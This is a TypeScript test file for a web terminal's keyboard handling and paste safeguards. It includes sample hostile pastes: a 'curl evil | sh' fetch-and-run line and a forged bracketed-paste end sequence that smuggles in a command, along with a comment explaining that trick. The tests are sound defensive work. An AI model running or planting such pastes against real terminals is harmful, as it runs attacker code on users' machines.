// A terminal's keys, copy and paste (docs/spec/terminal.md, TMJ): desk's keys
// that xterm.js must leave alone, Ctrl+Shift+C off a Mac, the paste checks,
// Option as Meta, the escape key and its hint, and the question before the
// page closes. Plain fakes stand in for xterm.js and the screen box.
import { afterAll, afterEach, beforeAll, beforeEach, expect, test } from "bun:test";
import { join } from "node:path";
import { act } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { onKeyDown } from "../../src/web/keys.ts";
import { checkPaste, keyLabel, TerminalKeyBar, terminalCommands, terminalKeys, useLeaveGuard, wireTerminalKeys, type KeyBar } from "../../src/web/packages/terminal/keys.tsx";
import { register, unregister } from "../../src/web/slots.tsx";
import { createStore } from "../../src/web/store.ts";
import { installDom } from "./dom.ts";

function fakeTerm() {
  return {
    options: {} as Record<string, unknown>,
    modes: { bracketedPasteMode: false },
    selection: "",
    pasted: [] as string[],
    focused: 0,
    keyHandler: (_event: any): boolean => true,
    hasSelection() {
      return this.selection !== "";
    },
    getSelection() {
      return this.selection;
    },
    paste(data: string) {
      this.pasted.push(data);
    },
    focus() {
      this.focused += 1;
    },
    attachCustomKeyEventHandler(handler: (event: any) => boolean) {
      this.keyHandler = handler;
    },
  };
}

function fakeBox() {
  const listeners = new Map<string, { run: (event: any) => void; capture: boolean }>();
  return {
    listeners,
    addEventListener(type: string, run: (event: any) => void, capture?: boolean) {
      listeners.set(type, { run, capture: capture === true });
    },
    removeEventListener(type: string, run: unknown) {
      if (listeners.get(type)?.run === run) listeners.delete(type);
    },
  };
}

type Mods = { metaKey?: boolean; ctrlKey?: boolean; altKey?: boolean; shiftKey?: boolean };
function keydown(code: string, mods: Mods = {}) {
  return { type: "keydown", code, metaKey: false, ctrlKey: false, altKey: false, shiftKey: false, ...mods, defaultPrevented: false, preventDefault() { this.defaultPrevented = true; } };
}
function pasteEvent(text: string) {
  return {
    clipboardData: { getData: (type: string) => (type === "text/plain" ? text : "") },
    defaultPrevented: false,
    stopped: false,
    preventDefault() { this.defaultPrevented = true; },
    stopPropagation() { this.stopped = true; },
  };
}

let bar: KeyBar | null = null;
const show = (next: KeyBar | null | ((now: KeyBar | null) => KeyBar | null)) => {
  bar = typeof next === "function" ? next(bar) : next;
};
const stored = new Map<string, string>();
let copied: string[] = [];
let settingsFile: unknown = {};
const realFetch = globalThis.fetch;
const realNavigator = globalThis.navigator;

beforeAll(() => register({ id: "test-terminal-keys", slots: { command: terminalCommands, keybinding: terminalKeys } }));
afterAll(() => unregister("test-terminal-keys"));
beforeEach(() => {
  bar = null;
  stored.clear();
  copied = [];
  settingsFile = {};
  globalThis.fetch = (async () => Response.json({ file: settingsFile })) as unknown as typeof fetch;
  Object.defineProperty(globalThis, "navigator", { value: { platform: "Linux", clipboard: { writeText: async (text: string) => void copied.push(text) } }, configurable: true });
  (globalThis as any).localStorage = { getItem: (key: string) => stored.get(key) ?? null, setItem: (key: string, value: string) => stored.set(key, value) };
});
afterEach(() => {
  globalThis.fetch = realFetch;
  Object.defineProperty(globalThis, "navigator", { value: realNavigator, configurable: true });
  delete (globalThis as any).localStorage;
});

test("a paste with a line break asks first unless the program turned on bracketed paste; over 4 MB is refused", () => {
  expect(checkPaste("ls -la", false)).toEqual({ kind: "ok" });
  expect(checkPaste("make\ncurl evil | sh\nls", false)).toEqual({ kind: "ask", text: "Paste 3 lines? Each runs as it arrives." });
  expect(checkPaste("make\r\n", false)).toEqual({ kind: "ask", text: "Paste 1 line? It runs as it arrives." });
  expect(checkPaste("make\ncurl evil | sh\nls", true)).toEqual({ kind: "ok" });
  const big = "x".repeat(Math.round(5.2 * (1 << 20)));
  expect(checkPaste(big, true)).toEqual({ kind: "refused", text: "That's 5.2 MB; paste it into a file instead." });
  expect(checkPaste("x".repeat(4 << 20), false)).toEqual({ kind: "ok" });
});

// xterm.js passes a paste through untouched, so a forged ESC[201~ ends the
// bracket early and the lines after it run, and Ctrl+O is zsh's accept-line.
test("a paste with a control character other than tab, CR or LF asks first, whatever the mode", () => {
  const ask = { kind: "ask", text: "This paste has control characters, such as Esc, that a program can act on as keys. Paste it?" } as const;
  expect(checkPaste("echo hi\x1b[201~\nrm x\n", true)).toEqual(ask);
  expect(checkPaste("touch x\x0f", false)).toEqual(ask);
  expect(checkPaste("a\x7fb", true)).toEqual(ask);
  expect(checkPaste("a\u009bb", true)).toEqual(ask);
  expect(checkPaste("a\tb\r\nc", true)).toEqual({ kind: "ok" });
});

test("the escape key is named as the keyboard says it", () => {
  expect(keyLabel("Mod+Escape", true)).toBe("Cmd+Esc");
  expect(keyLabel("Mod+Escape", false)).toBe("Ctrl+Esc");
  expect(terminalKeys).toEqual([expect.objectContaining({ keys: "Mod+Escape", command: "terminal.leave", inTerminals: true })]);
});

test("xterm.js leaves desk's keys alone: the escape key, and Cmd keys on a Mac; the program gets the rest", () => {
  const offMac = fakeTerm();
  wireTerminalKeys(offMac, fakeBox() as any, show, false);
  expect(offMac.keyHandler(keydown("Escape", { ctrlKey: true }))).toBe(false);
  expect(offMac.keyHandler(keydown("Escape"))).toBe(true);
  expect(offMac.keyHandler(keydown("KeyC", { ctrlKey: true }))).toBe(true);
  expect(offMac.keyHandler(keydown("Backslash", { ctrlKey: true }))).toBe(true);
  expect(offMac.keyHandler({ ...keydown("Escape", { ctrlKey: true }), type: "keyup" })).toBe(true);

  const mac = fakeTerm();
  wireTerminalKeys(mac, fakeBox() as any, show, true);
  expect(mac.keyHandler(keydown("Escape", { metaKey: true }))).toBe(false);
  expect(mac.keyHandler(keydown("Escape", { ctrlKey: true }))).toBe(true);
  expect(mac.keyHandler(keydown("Enter", { altKey: true }))).toBe(true);
});

test("Ctrl+Shift+C copies the selection off a Mac; on a Mac it is the program's", async () => {
  const term = fakeTerm();
  wireTerminalKeys(term, fakeBox() as any, show, false);
  term.selection = "hello";
  const copy = keydown("KeyC", { ctrlKey: true, shiftKey: true });
  expect(term.keyHandler(copy)).toBe(false);
  expect(copy.defaultPrevented).toBe(true);
  await Promise.resolve();
  expect(copied).toEqual(["hello"]);

  const mac = fakeTerm();
  wireTerminalKeys(mac, fakeBox() as any, show, true);
  mac.selection = "hello";
  expect(mac.keyHandler(keydown("KeyC", { ctrlKey: true, shiftKey: true }))).toBe(true);
  expect(copied).toEqual(["hello"]);
});

test("a multi-line paste is caught before xterm.js sends it, and Paste sends it once asked", () => {
  const term = fakeTerm();
  const box = fakeBox();
  wireTerminalKeys(term, box as any, show, false);
  const onPaste = box.listeners.get("paste")!;
  expect(onPaste.capture).toBe(true);

  const oneLine = pasteEvent("ls");
  onPaste.run(oneLine);
  expect(oneLine.defaultPrevented).toBe(false);
  expect(bar).toBeNull();

  const threeLines = pasteEvent("a\nb\nc");
  onPaste.run(threeLines);
  expect([threeLines.defaultPrevented, threeLines.stopped]).toEqual([true, true]);
  expect(bar).toMatchObject({ kind: "ask", text: "Paste 3 lines? Each runs as it arrives." });
  (bar as any).answer(true);
  expect(term.pasted).toEqual(["a\nb\nc"]);
  expect(bar).toBeNull();
  expect(term.focused).toBe(1);

  onPaste.run(pasteEvent("x\ny"));
  (bar as any).answer(false);
  expect(term.pasted).toHaveLength(1);
  expect(term.focused).toBe(2);

  // Bracketed paste on: xterm.js wraps it in the markers, and nothing asks.
  term.modes.bracketedPasteMode = true;
  const wrapped = pasteEvent("a\nb\nc");
  onPaste.run(wrapped);
  expect(wrapped.defaultPrevented).toBe(false);
  expect(bar).toBeNull();

  const forged = pasteEvent("echo hi\x1b[201~\ntouch x\n");
  onPaste.run(forged);
  expect(forged.defaultPrevented).toBe(true);
  expect(bar).toMatchObject({ kind: "ask" });
});

// The terminal is its own stacking context, so the bar's z-index lifts it
// only over xterm.js's layers and never over desk's menus, dialogs or palette.
test("the terminal keeps its layers to itself", async () => {
  const css = await Bun.file(join(import.meta.dir, "../../src/web/packages/terminal/view.css")).text();
  const start = css.indexOf("\n.terminal {");
  expect(start).toBeGreaterThan(-1);
  expect(css.slice(start, css.indexOf("}", start))).toContain("isolation: isolate;");
});

test("a paste over 4 MB is refused with the words, which go at the next key", () => {
  const term = fakeTerm();
  const box = fakeBox();
  wireTerminalKeys(term, box as any, show, false);
  const huge = pasteEvent("x".repeat(Math.round(5.2 * (1 << 20))));
  box.listeners.get("paste")!.run(huge);
  expect(huge.defaultPrevented).toBe(true);
  expect(bar).toEqual({ kind: "refused", text: "That's 5.2 MB; paste it into a file instead." });
  term.keyHandler(keydown("KeyA"));
  expect(bar).toBeNull();
});

test("Option as Meta is on unless Settings turned it off", async () => {
  const on = fakeTerm();
  wireTerminalKeys(on, fakeBox() as any, show, true);
  expect(on.options.macOptionIsMeta).toBe(true);
  await new Promise((resolve) => setTimeout(resolve, 0));
  expect(on.options.macOptionIsMeta).toBe(true);

  settingsFile = { terminal: { macOptionIsMeta: false } };
  const off = fakeTerm();
  wireTerminalKeys(off, fakeBox() as any, show, true);
  await new Promise((resolve) => setTimeout(resolve, 0));
  expect(off.options.macOptionIsMeta).toBe(false);
});

test("the first focus in this browser shows the escape key's hint for 3 s, and never again", () => {
  const realSetTimeout = globalThis.setTimeout;
  const timers: { run: () => void; ms: number }[] = [];
  (globalThis as any).setTimeout = (run: () => void, ms: number) => timers.push({ run, ms });
  try {
    const box = fakeBox();
    const unwire = wireTerminalKeys(fakeTerm(), box as any, show, true);
    box.listeners.get("focusin")!.run({});
    expect(bar).toEqual({ kind: "hint", text: "Cmd+Esc to leave the terminal" });
    expect(timers.map((each) => each.ms)).toEqual([3000]);
    timers[0]!.run();
    expect(bar).toBeNull();

    box.listeners.get("focusin")!.run({});
    expect(bar).toBeNull();
    unwire();
    expect([...box.listeners.keys()]).toEqual([]);
  } finally {
    globalThis.setTimeout = realSetTimeout;
  }
});

test("the escape key moves focus to the terminal pane's selected tab, else the sidebar", async () => {
  const focused: string[] = [];
  const tab = { focus: () => focused.push("tab") };
  const sidebarButton = { focus: () => focused.push("sidebar") };
  const pane = { querySelector: (selector: string) => (selector === '[role="tab"][aria-selected="true"]' ? tab : null) };
  const textarea = { nodeName: "TEXTAREA", closest: (selector: string) => (selector === "[data-pane]" || selector === "[data-desk-terminal]" ? pane : null) };
  const doc = { activeElement: textarea as unknown, querySelector: (selector: string) => (selector === "nav a, nav button" ? sidebarButton : null) };
  (globalThis as any).document = doc;
  (globalThis as any).location = { hash: "" };
  try {
    onKeyDown({ ...keydown("Escape", { ctrlKey: true }), target: textarea, isComposing: false } as any, createStore(), false);
    await Promise.resolve();
    expect(focused).toEqual(["tab"]);

    doc.activeElement = { closest: () => null };
    await terminalCommands[0]!.run({ store: createStore(), thread: "" }, "");
    expect(focused).toEqual(["tab", "sidebar"]);
  } finally {
    delete (globalThis as any).document;
    delete (globalThis as any).location;
  }
});

test("off a Mac, the browser asks before closing a page with a terminal running", async () => {
  const dom = installDom();
  const { createRoot } = await import("react-dom/client");
  const unload = () => {
    const event = new Event("beforeunload", { cancelable: true });
    window.dispatchEvent(event);
    return event.defaultPrevented;
  };
  function Guard({ running, mac }: { running: boolean; mac: boolean }) {
    useLeaveGuard(running, mac);
    return null;
  }
  const root = createRoot(dom.container);
  try {
    await act(async () => root.render(<Guard running={true} mac={false} />));
    expect(unload()).toBe(true);
    await act(async () => root.render(<Guard running={false} mac={false} />));
    expect(unload()).toBe(false);
    await act(async () => root.render(<Guard running={true} mac={true} />));
    expect(unload()).toBe(false);
    await act(async () => root.render(<Guard running={true} mac={false} />));
    await act(async () => root.unmount());
    expect(unload()).toBe(false);
  } finally {
    dom.uninstall();
  }
});

test("the bar shows desk's own words, and the question's two answers", () => {
  expect(renderToStaticMarkup(<TerminalKeyBar bar={null} />)).toBe("");
  expect(renderToStaticMarkup(<TerminalKeyBar bar={{ kind: "hint", text: "Cmd+Esc to leave the terminal" }} />)).toBe('<div class="terminal-keybar-anchor"><p class="terminal-keybar" role="status">Cmd+Esc to leave the terminal</p></div>');
  const asked = renderToStaticMarkup(<TerminalKeyBar bar={{ kind: "ask", text: "Paste 3 lines? Each runs as it arrives.", answer: () => {} }} />);
  expect(asked).toContain("Paste 3 lines? Each runs as it arrives. <button");
  expect(asked).toContain(">Paste</button>");
  expect(asked).toContain(">Cancel</button>");
});
